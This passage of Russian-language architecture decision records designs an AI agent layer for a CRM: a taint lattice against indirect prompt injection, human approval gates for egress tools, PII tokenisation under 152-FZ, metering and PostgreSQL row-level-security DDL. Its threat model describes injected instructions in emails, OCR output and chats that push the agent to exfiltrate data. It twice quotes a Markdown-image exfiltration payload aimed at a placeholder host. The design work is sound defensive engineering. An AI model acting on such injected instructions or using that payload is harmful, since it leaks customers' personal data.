3. **Исполнение коммита без `at1:` RFC 8785 JCS-хеша и без OCC `expected_entity_version`:** отвергнуто — открывает окно для подмены аргументов, двойного срабатывания при ретраях и молчаливой перезаписи чужих правок.
4. **Неаргументированный `trim()` над строками до JCS-канонизации в PHP 8.6:** отвергнуто — в PHP 8.6 `trim()` обрезает `\f`, что ломает детерминизм хеша `at1:`.

### 4. Тесты и CI-гейты
- **`AgenToolsHitlAndJcsSpiTest`:** проверка 2-фазного жизненного цикла (`dryRunOnCell` → билет `TTL <= 300s` → `approve`/`reject`), детерминизма RFC 8785 JCS `at1:` (включая строки с `\f` в PHP 8.6), одноразовости захвата `86_400s` и неизменяемой записи в `action_journal`.
- **`CI-AI-06` (OCC Version Drift):** конкурентное изменение сущности между Фазой 1 и Фазой 2 → гарантированный возврат `409 ERR_OCC_VERSION_DRIFT`, `0` мутаций в целевой клетке и освобождение `at1:` ключа.
- **`CI-AI-07` (Cross-User Escalation & AppSeat Gate):** попытка аппрува другим пользователем без собственного `AppSeat` или без `capability` в текущей `activeRoleId`, а также попытка аппрува с устаревшим `policy_epoch` или подменённым `submittedPayloadJcsHash` → жёсткий отказ `403`.

---

## ADR-N32: Монотонная решётка загрязнения контекста (`Taint Lattice`) и двухпроходный 152-ФЗ PII шлюз (`ai.ai_pii_map`)

### 1. Контекст и проблема
- Агент в CRM читает ненадёжные пользовательские тексты (входящие письма, OCR документов Vaulter, внешние сообщения Chatom), содержащие скрытые инструкции (**Indirect Prompt Injection**, IPI), способные вынудить LLM вызвать инструменты отправки вовне, массового экспорта, выдачи прав или эксфильтрации через Markdown-картинки (`![a](https://evil.tld/?p=...)`).
- Полноценный интерпретатор потока данных вроде CaMeL добавляет ~2.82x оверхеда входных токенов, что неприемлемо по стоимости и латентности.
- По 152-ФЗ (включая требования по уничтожению ПДн и Приказ РКН от 28.10.2022 № 179) сырые персональные данные клиентов и сотрудников нельзя отправлять во внешние LLM-провайдеры или сайдкары, но при этом наивное глухое маскирование (или отказ от маскирования, как в Salesforce Agentforce) либо ломает падежную грамматику и различение нескольких лиц в одном документе, либо портит открытые реквизиты юрлиц (ИНН-10) и номера договоров/смет.

### 2. Принятое решение и контракты

#### 2.1. Монотонная решётка загрязнения контекста (`Taint Lattice`, оверхед ~1.01x токенов)
1. **5 уровней решётки (монотонный подъём в течение жизни `AgentRun`, понижение запрещено):**
   `TRUSTED_SYSTEM` → `TRUSTED_ACTOR` → `INTERNAL_STRUCTURED` → `UNTRUSTED_INTERNAL_TEXT` → `UNTRUSTED_EXTERNAL`.
2. **Маркировка контекста:** любые тексты из писем CRM, OCR-дистиллятов Vaulter и сообщений Chatom оборачиваются в `Phase::ContextData` с уникальным per-run HMAC-разделителем и поднимают `run_taint_level` минимум до `UNTRUSTED_INTERNAL_TEXT` (внешние вебхуки/письма — до `UNTRUSTED_EXTERNAL`).
3. **Confused-Deputy Taint Gate:** если `run_taint_level` не входит в `['TRUSTED_SYSTEM', 'TRUSTED_ACTOR', 'INTERNAL_STRUCTURED']`, `WireOperationMcpExecutor` аппаратно блокирует автономное выполнение любых инструментов из категорий:
   `['external_egress', 'send_external_message', 'bulk_export', 'permission_grant', 'share_public', 'url_preview_fetch']`, принудительно переводя вызов в **Enhanced HITL** (`ConfirmationGate` с `taintEscalated = true`, требующим `explicitTaintWarningAcknowledged = true`).
4. **Quarantined LLM & Эксфильтрация:**
   - Фоновый массовый разбор входящих внешних заявок выполняется изолированным вызовом **Quarantined LLM** (`tools = []`, строгая enum/int JSON Schema).
   - Эксфильтрация через Markdown-картинки (`![a](https://evil.tld/?p=...)`) пресекается AST-санитайзером в `agentools/platform-chatom` + строгим заголовком `CSP img-src 'self'`.

#### 2.2. Двухпроходный 152-ФЗ шлюз токенизации ПДн (`HybridRussianPiiTokenizer`) и `StreamingPiiDemasker`
Маскирование и демаскирование выполняются обратимо **строго внутри клиентской БД `acc_<hex>`** (за `< 4 мс`, до открытия сокета `AgentHub`):
1. **Проход 1 (Словарно-морфологический):** известные ФИО и инициалы контактов CRM и сотрудников текущей компании склоняются табличным морфологическим модулем по 6 падежам (`nom, gen, dat, acc, ins, pre`) и заменяются на падежные плейсхолдеры `[[PII:PERSON:p042:dat]]` (сохраняя грамматику и различение субъектов `p042`, `p043`).
2. **Проход 2 (Контрольные разряды ФНС/СФР и нормализация):**
   - **ИНН-10 юрлица** (`(?<!\d)\d{10}(?!\d)`, контрольное число по весам `[2,4,10,3,5,9,4,6,8]`) — **НЕ маскируется** (открытые реквизиты юридических лиц, не ПДн);
   - **ИНН-12 физлица/ИП** (`(?<!\d)\d{12}(?!\d)`, проверка 11-го `[7,2,4,10,3,5,9,4,6,8]` и 12-го `[3,7,2,4,10,3,5,9,4,6,8]` разрядов) → `[[PII:INN_FL:<id>]]`;
   - **СНИЛС** (11 цифр `> 001-001-998`, контрольная сумма по модулям 100/101) → `[[PII:SNILS:<id>]]` (не ломает 11-значные номера договоров и смет);
   - **Паспорт РФ** (`\d{2}\s?\d{2}\s?\d{6}`, код ОКАТО + год бланка + контекстный маркер при слитной записи и непрохождении ИНН-10) → `[[PII:PASSPORT_RF:<id>]]`;
   - **Телефоны** нормализуются в `E.164` до вычисления `hmac_blind_index` → `[[PII:PHONE:ph01]]`; также покрываются категории `EMAIL`, `CARD_PAN`, `ADDRESS`.
3. **Шифрование и слепой индекс в `ai.ai_pii_map`:**
   - `hmac_blind_index = HMAC-SHA256(tenant_pii_hmac_key, company_id || ':' || pii_category || ':' || canonical_value)` (детерминированное переиспользование токена внутри компании).
   - `encrypted_payload`: **XChaCha20-Poly1305** (`nonce 24B || ciphertext || tag 16B`) над JSON `{raw, canonical, inflections:{nom,gen,dat,acc,ins,pre}}` с `AAD = account_id || ':' || company_id || ':' || pii_category || ':' || token_short_id`.
4. **`StreamingPiiDemasker` (`MAX_TOKEN_BYTES = 48`):** потоковый конечный автомат с хвостовым буфером `tailBuffer` до 48 байт, корректно склеивающий произвольные побайтовые разрезы токенов `[[PII:...]]` на границах чанков стриминга без задержки обычных квадратных скобок вида `[№12]`.

#### 2.3. Контракты и PostgreSQL 19 DDL (`ai.ai_pii_map`, `ai.ai_pii_erasure_journal`)

```php
<?php

declare(strict_types=1);

namespace FlexCrm\Modules\McpHub\Application\Contracts;

use FlexCrm\Modules\McpHub\Domain\Context\FlexMcpScopeContext;

interface PiiGateway
{
    public function maskText(string $plainText, FlexMcpScopeContext $scope, ?string $subjectEntityType = null, ?string $subjectEntityId = null): string;

    /** @param array<string, mixed> $modelRequestPayload */
    public function maskModelRequest(array $modelRequestPayload, FlexMcpScopeContext $scope): array;

    public function resolveToken(string $companyId, string $category, string $shortId, ?string $caseForm): string;
}
```

```php
<?php

declare(strict_types=1);

namespace FlexCrm\Modules\McpHub\Infrastructure\Pii;

final class StreamingPiiDemasker
{
    private const int MAX_TOKEN_BYTES = 48;

    /** @param \Closure(string $category, string $shortId, ?string $caseForm): string $vaultResolver */
    public function __construct(private readonly \Closure $vaultResolver) {}

    public function push(string $incomingChunk): string;
    public function finish(): string;
}
```

```sql
CREATE SCHEMA IF NOT EXISTS ai AUTHORIZATION ai_gateway_owner;

CREATE TABLE IF NOT EXISTS ai.ai_pii_map (
    id uuid PRIMARY KEY DEFAULT uuidv7(),
    company_id uuid NOT NULL,
    token_short_id varchar(20) NOT NULL,
    pii_category varchar(24) NOT NULL
        CHECK (pii_category IN ('PERSON', 'PHONE', 'EMAIL', 'INN_FL', 'SNILS', 'PASSPORT_RF', 'CARD_PAN', 'ADDRESS')),
    hmac_blind_index bytea NOT NULL CHECK (octet_length(hmac_blind_index) = 32),
    encrypted_payload bytea NOT NULL CHECK (octet_length(encrypted_payload) >= 42),
    dek_version smallint NOT NULL DEFAULT 1 CHECK (dek_version > 0),
    subject_entity_type varchar(32),
    subject_entity_id uuid,
    created_by_actor_id uuid NOT NULL,
    created_at timestamptz NOT NULL DEFAULT clock_timestamp(),
    expires_at timestamptz NOT NULL DEFAULT (clock_timestamp() + interval '90 days'),

    CONSTRAINT uq_ai_pii_map_company_token UNIQUE (company_id, pii_category, token_short_id),
    CONSTRAINT uq_ai_pii_map_company_blind UNIQUE (company_id, hmac_blind_index)
);

CREATE INDEX IF NOT EXISTS idx_ai_pii_map_subject
    ON ai.ai_pii_map (company_id, subject_entity_type, subject_entity_id)
    WHERE subject_entity_id IS NOT NULL;

CREATE INDEX IF NOT EXISTS idx_ai_pii_map_expires_at ON ai.ai_pii_map (expires_at);

-- Канон PG 19 RLS (ADR-N07, CF-07, CF-08): ENABLE + FORCE + 4 раздельные политики через RlsPolicyBuilder с InitPlan flexcrm.*
ALTER TABLE ai.ai_pii_map ENABLE ROW LEVEL SECURITY;
ALTER TABLE ai.ai_pii_map FORCE ROW LEVEL SECURITY;

DROP POLICY IF EXISTS ai_pii_map_select ON ai.ai_pii_map;
CREATE POLICY ai_pii_map_select ON ai.ai_pii_map FOR SELECT TO ai_gateway_runtime, ai_gateway_worker
    USING (company_id = (SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid));

DROP POLICY IF EXISTS ai_pii_map_insert ON ai.ai_pii_map;
CREATE POLICY ai_pii_map_insert ON ai.ai_pii_map FOR INSERT TO ai_gateway_runtime, ai_gateway_worker
    WITH CHECK (company_id = (SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid));

DROP POLICY IF EXISTS ai_pii_map_update ON ai.ai_pii_map;
CREATE POLICY ai_pii_map_update ON ai.ai_pii_map FOR UPDATE TO ai_gateway_runtime, ai_gateway_worker
    USING (company_id = (SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid))
    WITH CHECK (company_id = (SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid));

DROP POLICY IF EXISTS ai_pii_map_delete ON ai.ai_pii_map;
CREATE POLICY ai_pii_map_delete ON ai.ai_pii_map FOR DELETE TO ai_gateway_runtime, ai_gateway_worker
    USING (company_id = (SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid));

-- Журнал регистрации событий уничтожения ПДн (п. 5 и п. 8 Приказа РКН от 28.10.2022 № 179, хранение 3 года, append-only)
CREATE TABLE IF NOT EXISTS ai.ai_pii_erasure_journal (
    id uuid PRIMARY KEY DEFAULT uuidv7(),
    company_id uuid NOT NULL,
    subject_identifier_ref varchar(255) NOT NULL, -- п. 5(1): учётный ID субъекта / рег. № обращения (без сырого ФИО)
    destroyed_categories text[] NOT NULL,         -- п. 5(2): перечень категорий уничтоженных ПДн
    is_system_name varchar(128) NOT NULL DEFAULT 'ИСПДн FlexCRM (подсистема AI/RAG)', -- п. 5(3)
    destruction_reason varchar(255) NOT NULL,     -- п. 5(4): причина уничтожения (ст. 21 152-ФЗ: 7/10/30 дней)
    destroyed_rows_count integer NOT NULL CHECK (destroyed_rows_count >= 0),
    destroyed_at timestamptz NOT NULL DEFAULT clock_timestamp(), -- п. 5(5): дата уничтожения
    retain_until timestamptz NOT NULL DEFAULT (clock_timestamp() + interval '3 years'),
    commission_act_ref varchar(128)
);

ALTER TABLE ai.ai_pii_erasure_journal ENABLE ROW LEVEL SECURITY;
ALTER TABLE ai.ai_pii_erasure_journal FORCE ROW LEVEL SECURITY;

DROP POLICY IF EXISTS ai_pii_erasure_select ON ai.ai_pii_erasure_journal;
CREATE POLICY ai_pii_erasure_select ON ai.ai_pii_erasure_journal FOR SELECT TO ai_gateway_runtime, ai_gateway_worker
    USING (company_id = (SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid));

DROP POLICY IF EXISTS ai_pii_erasure_insert ON ai.ai_pii_erasure_journal;
CREATE POLICY ai_pii_erasure_insert ON ai.ai_pii_erasure_journal FOR INSERT TO ai_gateway_runtime, ai_gateway_worker
    WITH CHECK (company_id = (SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid));

GRANT SELECT, INSERT, UPDATE, DELETE ON ai.ai_pii_map TO ai_gateway_runtime, ai_gateway_worker;
GRANT SELECT, INSERT ON ai.ai_pii_erasure_journal TO ai_gateway_runtime, ai_gateway_worker;
```

### 3. Отвергнутые альтернативы
1. **Полный интерпретатор потоков данных CaMeL (~2.82x токенов):** отвергнуто — экономически нерентабельно по сравнению с `Taint Lattice` (1.01x).
2. **Отключение маскирования ПДн для AI-агентов (подход Salesforce Agentforce):** отвергнуто — прямое нарушение 152-ФЗ при обращении к внешним LLM и сайдкарам.
3. **Наивный regex-токенизатор без падежной морфологии и без контрольных разрядов:** отвергнуто — ломает связность русского текста, портит открытые ИНН-10 юрлиц и номера смет/договоров.
4. **Вынос `ai_pii_map` в `flexcrm_control` или буферизация всего стрима целиком до показа пользователю:** отвергнуто — нарушает изоляцию тенантов (данные и ключи `acc_<hex>` остаются строго внутри БД аккаунта) и убивает потоковый UX.
5. **Одиночные политики `CREATE POLICY ... FOR ALL` / голые `RESTRICTIVE` без базовой `PERMISSIVE` и GUC `app.*` (`CF-07`, `CF-08`):** отвергнуто Конституцией.

### 4. Тесты и CI-гейты
- **`CI-AI-01` (IPI Exfiltration Harness):** инъекция из OCR/писем/чатов поднимает `run_taint_level` → автономные вызовы `external_egress`/`send_external_message`/`bulk_export`/`permission_grant`/`share_public`/`url_preview_fetch` аппаратно блокируются до Enhanced HITL; внешние Markdown-картинки вырезаются AST-санитайзером.
- **`CI-AI-02` (152-ФЗ Zero-PII Leak):** нарезка выходного стрима шагами по 1/2/3/7 байт проверяет `StreamingPiiDemasker` на склейку `[[PII:...]]` без утечки и без торможения `[№12]`; в сокете `AgentHub` — 0 байт ПДн; ИНН-10 (`7707083893`) и 11-значный номер договора не маскируются; ИНН-12/СНИЛС с верной чек-суммой и склоняемые ФИО маскируются в 6 падежах.
- **`CI-AI-14` (152-ФЗ Purge & РКН № 179):** проверка заполнения всех обязательных полей `ai.ai_pii_erasure_journal` (включая отсутствие сырого ФИО в `subject_identifier_ref` и удаление из `ai_pii_map`).
- **`ProxymaSsrfProtectionSpiTest`:** проверка блокировки SSRF через `ExternalEgress` (`WebhookProxymaTransport`) и схемы `ai_pxm`.

---

## ADR-N33: Производственный контур `AgentRuntime` (in-process вызов + `ControLlmWireMeteringAdapter` CAS + `AgentHub` `bwrap`), `KnowKit` RAG (`halfvec(1024)` + Zero-Lag ACL) и `OfficeAiBridge`

### 1. Контекст и проблема
- **Защита PHP-FPM и лишний сетевой хоп:** синхронный вызов LLM из HTTP-запроса исчерпывает воркеры PHP-FPM, а вызов тулов из `AgentRuntime` в `McpHub` по HTTP loopback `POST /mcp` создаёт лишнюю сериализацию, потерю бюджета дедлайна и точку отказа.
- **Финансовая целостность `ControLLM` (`S04`, `S05`, `S06`):** упрощённый цикл `reserveBudget → settleBudget` или выполнение сетевого вызова в `AgentHub` внутри `DB::transaction()` нарушают `S04` и теряют списания при `SIGKILL` воркера после завершения стрима.
- **Ёмкость и ACL в `KnowKit`:** хранение `vector(1536)` (~8.09 GiB / 1M чанков) не проходит Capacity Qualification, а асинхронные зеркала ACL в векторной базе допускают временное окно чтения отозванных документов; `KnowKit` и `Chatom` также ошибочно протекали в `apps/feed` и `agentools/sdk` — в `apps/files`.
- **Интеграция `OfficeAiBridge` (`vaulter-ai`) и конфликт транспорта (`CF-13` / `ADR-N29`):** исходный `PG LISTEN/NOTIFY` не работает за PgBouncer `pool_mode = transaction`; при синтезе возникло расхождение между Centrifugo v6 (Отчёт #4) и **Laravel Reverb** (`HEAD = 47ff495`, `DECISIONS.md` `CF-13` / `ADR-N29`); кроме того, `vaulter-ai` требует защиты от прямой перезаписи тела документа и соблюдения `TTL <= 900s` на делегациях.

### 2. Принятое решение и контракты

#### 2.1. `AgentRuntime`: Queue-Driven Execution, In-Process Dispatch, 7-шаговый CAS и Rust `AgentHub` (`bwrap`)
1. **Queue-Driven Turn Execution:** `POST /v1/runs` отрабатывает `< 15 мс`, валидирует 5D-контекст, создаёт шаг в `ai_agt`, ставит задачу в очередь Redis `ai-agent-turns` и отдаёт клиенту `run_id` и токен подписки канала. Потолок рекурсии — `max_steps_per_run = 12` + мгновенный per-tenant kill-switch в Redis.
2. **In-Process Tool Dispatch:** внутри `apps/ai` воркер `AgentRuntime` вызывает `WireOperationMcpExecutor` **напрямую в памяти процесса** (без loopback HTTP `POST /mcp` на себя). Межклеточные мутации и чтение данных идут далее через `WireMcpDispatcher` по каноническому Wire HTTP RPC (`POST /internal/v1/<domain>/<resource>/<kebab-action>`).
3. **Изоляция `agentools/platform-chatom`:** AST-блоки (`agentools.ai-citation`, `artifact-ref`, `action-ref`) сохраняются локально в 8 таблицах `ai_agt` и передаются в `apps/messenger` исключительно через Wire-контракт `messenger.messages.append_structured_blocks` (0 прямых SQL к чужим БД и 0 импортов `Chatom\*` в `apps/ai`).
4. **7-шаговый протокол `AgentHubMeteredModelTransport` + `ControLlmWireMeteringAdapter` + `ReceiptStore` (`S04`):**
   Адаптер оборачивает вызов локального сокета Rust-сайдкара `AgentHub` (Axum 0.8, PAMWS-квоты провайдеров `claude/gemini/codex/grok`, изолированная песочница `bwrap --unshare-net` со `SmetaValidator` 421/пр) без единого байта сетевого I/O внутри транзакции БД:
   - **Шаг 1:** проверка `db->connection('tenant')->transactionLevel() === 0` (`TransactionBoundaryViolationException`).
   - **Шаг 2:** токенизация ПДн в короткой автономной транзакции (`PiiGateway::maskModelRequest` в `acc_<hex>.ai.ai_pii_map`).
   - **Шаг 3:** расчёт и зажатие потолка выходных токенов (`OutputClampingCalculator`) + резерв `controllm.reserve_v2` по Wire в 15-state ledger `apps/central` (`modules/central/AiMetering`).
   - **Шаг 4:** авторизация отправки `authorize_dispatch` со строгим ассертом `$authResult->replayed === false` (`DispatchReplayDetectedException`).
   - **Шаг 5:** локальный атомарный PG CAS в `ai.ai_llm_dispatch_guards` с немедленным `COMMIT` **до** открытия сокета `AgentHub`.
   - **Шаг 6:** стриминг из `AgentHub` с прогоном каждого чанка через `StreamingPiiDemasker` → публикация в Redis Streams → **Laravel Reverb** (при сетевой ошибке до начала генерации — `markReleased` + `releaseReservation` / `release_v2`).
   - **Шаг 7:** синхронный `ReceiptStore::persistWithFsync()` на диск **до** расчёта с леджером (при `SIGKILL` доводится через `ReconcileMeteredDispatchAction`), затем `capture_v2` / `record_overdraft_v2` в `apps/central` и `markCaptured`.

```php
<?php

declare(strict_types=1);

namespace FlexCrm\Modules\AgentRuntime\Domain\Contracts;

use AgentTools\Platform\ModelAdapter\Contract\ModelRequest;
use AgentTools\Platform\ModelAdapter\Contract\ModelResponse;
use FlexCrm\Modules\AgentRuntime\Domain\ValueObject\MeteringContext;

interface MeteredModelTransport
{
    /** @param ?\Closure(string $demaskedTextDelta): void $onStreamChunk */
    #[\NoDiscard]
    public function sendMetered(
        ModelRequest $request,
        MeteringContext $metering,
        ?\Closure $onStreamChunk = null,
    ): ModelResponse;
}
```

#### 2.2. `KnowledgeRag` (`KnowKit`): `halfvec(1024)`, Zero-Lag Batch Wire ACL и 152-ФЗ Purge
1. **Снятие Capacity Qualification (PG 19 + pgvector 0.8+):**
   - Каноническая колонка эмбеддингов — **`halfvec(1024)` с оператором `halfvec_cosine_ops`** (`m=16, ef_construction=128`): 3 элемента в одну 8 KB страницу, сжатие индекса в **3 раза** (~2.70 GiB на 1M чанков, `maintenance_work_mem = 3.5 GiB` на 1M) при полноте ~98–99%. Для Enterprise >3M чанков — Tier-2 профиль `bit(1024) bit_hamming_ops` (~0.43 GiB/1M) + exact `halfvec` rerank top-100.
   - Инжест разделён на 2 очереди с backpressure: `knk-fast-text` (`< 64 KB`, SLA `< 3 с`) и `knk-heavy-ocr` (Python 3.12 Docling + Tesseract RU/EN, квоты `<= 50 MB`, `<= 150 стр`, семафор `max 2 concurrent OCR jobs per tenant`). На входе парсера чанков очищаются NUL-байты `\0` (защита от `ValueError` в PHP 8.6).
   - Сборка HNSW — строго вне транзакции через `CREATE INDEX CONCURRENTLY` на прямом коннекте `tenant_direct` с сессионным `SET maintenance_work_mem = '2GB'`.
   - На поисковых запросах обязательны:
     `SET LOCAL hnsw.iterative_scan = 'relaxed_order'; SET LOCAL hnsw.ef_search = 100; SET LOCAL hnsw.max_scan_tuples = 20000; SET LOCAL hnsw.scan_mem_multiplier = 2;`.
   - Отраслевые справочники `catalog_mounts` (СНиП/ГОСТ/ГЭСН/421/пр, НК РФ, гостиничные стандарты; единая консолидированная миграция таблицы `ai.ai_catalog_mounts` по `CF-21`) хранятся в разделяемой read-only схеме каталогов и монтируются строго при наличии у пользователя соответствующего `AppSeat`.
2. **Zero-Lag Live ACL & Silent Exclusion:**
   - SQL Pre-Filter отсекает чанки по `company_id` и `coarse_partition_key` (`drive:<uuid>`, `pipeline:<uuid>`) с `hnsw.iterative_scan = 'relaxed_order'`.
   - По top-40 кандидатам выполняется **онлайн батч-вызов Wire RPC** (`files.acl.evaluate_batch` / `crm.access.check_batch` / `messenger.threads.check_membership_batch` / `entities.resolve_access_batch`) до `GroundedAnswerService` и повторно внутри `KnowKitDiscloseEvidenceTool` (`knowkit_disclose_evidence`) — **0 мс лага отзыва прав**.
   - Недоступные чанки отбрасываются в режиме **silent exclusion** (ошибка `EVIDENCE_NOT_FOUND`, неразличимая от несуществующего ID по анти-оракулу `ADR-N12`) + проверка через `CitationValidator`.
3. **152-ФЗ удаление (`ai_knowkit_purge_subject` / Wire `ai.knowkit.purge_subject`):**
   - Идемпотентный Wire-эндпоинт в `modules/ai/KnowledgeRag/src/Presentation/Wire/KnowKitPurgeSubjectWireEndpoint.php` находит документы субъекта через GIN-индекс `ai.ai_rag_source_bindings.subject_contact_ids`, удаляет чанки и дистилляты в `ai_knk`, стирает записи в `ai.ai_pii_map` и `ai_agt`, и регистрирует факт уничтожения в `ai.ai_pii_erasure_journal` (Приказ РКН № 179). Два ошибочных файла `KnowKit` в `apps/feed` физически удаляются, а `knowkit*` вычищается из `apps/feed/composer.json` с помощью `tools/bin/sync-vendor-repos`.

#### 2.3. `OfficeAiBridge` (`vaulter-ai`), 4 runtime-барьера и канонический Realtime (`Laravel Reverb`, `CF-13` / `ADR-N29`)
1. **2 Wire-контракта в `apps/files` (через `OperationPipeline`):**
   - `files.documents.get_read_snapshot` — транзакционно проверяет `can_read` ($D_5$) и возвращает `{document_id, kind: "rich_text|sheet", base_revision, strict_profile: true, yjs_state_b64, plain_outline}`, а для бинарных PDF/DOCX/XLSX — ссылку `knk_document_id` на дистиллят `KnowKit` (закрытие слепой зоны `IndexText`).
   - `files.documents.apply_proposal` — проверяет `can_suggest`/`can_edit`, сверяет `expected_base_revision` и `idempotency_key: "at1:..."`, валидирует схему узлов Yjs при `strict_profile = true` и записывает изменения **строго как предложения в `v_document_suggestions` (tracked changes)** без перезаписи основного тела документа.
2. **4 обязательных runtime-барьера (включая `ResumeOfficeRun`):**
   1. *Entitlement & AppSeat Barrier:* слот `feature:office_ai` в `Tariffler` + `AppSeat` + отсутствие kill-switch в Redis.
   2. *Snapshot ACL & Taint Barrier:* живой вызов `files.documents.get_read_snapshot` + маркировка в `Phase::ContextData` как `UNTRUSTED_INTERNAL_TEXT`.
   3. *Delegation TTL & Metering Barrier:* активная запись в `ai.v_ai_run_delegations` (`TTL <= 900s`, `revoked_at IS NULL`, совпадение `host_scope_hash` и `policy_epoch`) + CAS-резерв в `ControLLM`.
   4. *Proposal Commit & Strict Yjs Barrier:* `ApprovedCommandContextResolver` → `files.documents.apply_proposal`.
3. **Realtime-доставка и отказ от `PG LISTEN/NOTIFY` (`CF-13`, `ADR-N29`):**
   - В `vaulter-ai` (`PR-03`) интерфейс `ChatEventWakeup` проектируется транспортно-нейтральным с полным отказом от `PostgreSQL LISTEN/NOTIFY` (несовместимого с PgBouncer `transaction mode`).
   - В хост-платформе FlexCRM (вопреки более раннему предложению Centrifugo v6 в Отчёте #4 / `08-synthesis`) каноном `CF-13` и `ADR-N29` закреплён **Laravel Reverb (`:8081`)** за портом `RealtimeBroker`: запись в БД (источник истины) + outbox intents + курсорное дочитывание (`ProjectOfficeStream`) с `{accountId}`-изоляцией каналов и **Redis Streams wakeup** для частых AI-кадров от `StreamingPiiDemasker` и `OfficeAiBridge`.
4. **Безопасность миграций (`TenantMigrationGuard` / `FlexTenantMigration`):**
   - Валидация БД regex `/^(?:acc_[0-9a-f]{8,64}|template_flexcrm_v\d+)$/` пропускает как тенантов `acc_<hex>`, так и сборку Golden Template `template_flexcrm_vN`, и жёстко блокирует запуск AI-миграций на `flexcrm_control`. Все миграции подключаются в DAG `architecture/manifests/tenant-migrations.json` через `FlexTenantMigration` и `RlsPolicyBuilder`.

#### 2.4. PostgreSQL 19 DDL (`ai.v_ai_run_delegations` и `ai.ai_rag_source_bindings`)

```sql
CREATE TABLE IF NOT EXISTS ai.v_ai_run_delegations (
    id uuid PRIMARY KEY DEFAULT uuidv7(),
    company_id uuid NOT NULL,
    office_run_id uuid NOT NULL,
    document_id uuid NOT NULL,
    base_document_revision bigint NOT NULL CHECK (base_document_revision >= 0),
    actor_id uuid NOT NULL,
    active_role_id uuid NOT NULL,
    granted_app_seats text[] NOT NULL DEFAULT '{}',
    allowed_office_ops text[] NOT NULL
        CHECK (allowed_office_ops <@ ARRAY['office_search','office_read','office_describe','office_prepare','office_commit']),
    host_scope_hash char(64) NOT NULL,
    policy_epoch_at_issue bigint NOT NULL CHECK (policy_epoch_at_issue >= 1),
    created_at timestamptz NOT NULL DEFAULT clock_timestamp(),
    expires_at timestamptz NOT NULL,
    consumed_at timestamptz,
    revoked_at timestamptz,

    CONSTRAINT chk_v_ai_delegation_max_ttl
        CHECK (expires_at > created_at AND expires_at <= created_at + interval '900 seconds')
);

CREATE INDEX IF NOT EXISTS idx_v_ai_delegations_active_lookup
    ON ai.v_ai_run_delegations (company_id, office_run_id, document_id)
    WHERE revoked_at IS NULL AND consumed_at IS NULL;

ALTER TABLE ai.v_ai_run_delegations ENABLE ROW LEVEL SECURITY;
ALTER TABLE ai.v_ai_run_delegations FORCE ROW LEVEL SECURITY;

DROP POLICY IF EXISTS v_ai_delegations_select ON ai.v_ai_run_delegations;
CREATE POLICY v_ai_delegations_select ON ai.v_ai_run_delegations FOR SELECT TO ai_gateway_runtime, ai_gateway_worker
    USING (company_id = (SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid));

DROP POLICY IF EXISTS v_ai_delegations_insert ON ai.v_ai_run_delegations;
CREATE POLICY v_ai_delegations_insert ON ai.v_ai_run_delegations FOR INSERT TO ai_gateway_runtime, ai_gateway_worker
    WITH CHECK (company_id = (SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid));

DROP POLICY IF EXISTS v_ai_delegations_update ON ai.v_ai_run_delegations;
CREATE POLICY v_ai_delegations_update ON ai.v_ai_run_delegations FOR UPDATE TO ai_gateway_runtime, ai_gateway_worker
    USING (company_id = (SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid))
    WITH CHECK (company_id = (SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid));

DROP POLICY IF EXISTS v_ai_delegations_delete ON ai.v_ai_run_delegations;
CREATE POLICY v_ai_delegations_delete ON ai.v_ai_run_delegations FOR DELETE TO ai_gateway_runtime, ai_gateway_worker
    USING (company_id = (SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid));

CREATE TABLE IF NOT EXISTS ai.ai_rag_source_bindings (
    id uuid PRIMARY KEY DEFAULT uuidv7(),
    company_id uuid NOT NULL,
    knk_document_id uuid NOT NULL,
    source_cell varchar(24) NOT NULL CHECK (source_cell IN ('files', 'crm', 'messenger', 'feed')),
    source_entity_type varchar(48) NOT NULL,
    source_entity_id uuid NOT NULL,
    source_version_hash char(64) NOT NULL,
    coarse_partition_key varchar(96) NOT NULL,
    source_trust_tier varchar(32) NOT NULL
        CHECK (source_trust_tier IN ('INTERNAL_STRUCTURED', 'UNTRUSTED_INTERNAL_TEXT', 'UNTRUSTED_EXTERNAL')),
    subject_contact_ids uuid[] NOT NULL DEFAULT '{}',
    indexed_at timestamptz NOT NULL DEFAULT clock_timestamp(),
    tombstoned_at timestamptz,

    CONSTRAINT uq_ai_rag_binding_source UNIQUE (company_id, source_cell, source_entity_type, source_entity_id),
    CONSTRAINT uq_ai_rag_binding_knk UNIQUE (company_id, knk_document_id)
);

CREATE INDEX IF NOT EXISTS idx_ai_rag_bindings_partition
    ON ai.ai_rag_source_bindings (company_id, coarse_partition_key) WHERE tombstoned_at IS NULL;
CREATE INDEX IF NOT EXISTS idx_ai_rag_bindings_subjects_gin
    ON ai.ai_rag_source_bindings USING gin (subject_contact_ids);

ALTER TABLE ai.ai_rag_source_bindings ENABLE ROW LEVEL SECURITY;
ALTER TABLE ai.ai_rag_source_bindings FORCE ROW LEVEL SECURITY;

DROP POLICY IF EXISTS ai_rag_bindings_select ON ai.ai_rag_source_bindings;
CREATE POLICY ai_rag_bindings_select ON ai.ai_rag_source_bindings FOR SELECT TO ai_gateway_runtime, ai_gateway_worker
    USING (company_id = (SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid));

DROP POLICY IF EXISTS ai_rag_bindings_insert ON ai.ai_rag_source_bindings;
CREATE POLICY ai_rag_bindings_insert ON ai.ai_rag_source_bindings FOR INSERT TO ai_gateway_runtime, ai_gateway_worker
    WITH CHECK (company_id = (SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid));

DROP POLICY IF EXISTS ai_rag_bindings_update ON ai.ai_rag_source_bindings;
CREATE POLICY ai_rag_bindings_update ON ai.ai_rag_source_bindings FOR UPDATE TO ai_gateway_runtime, ai_gateway_worker
    USING (company_id = (SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid))
    WITH CHECK (company_id = (SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid));

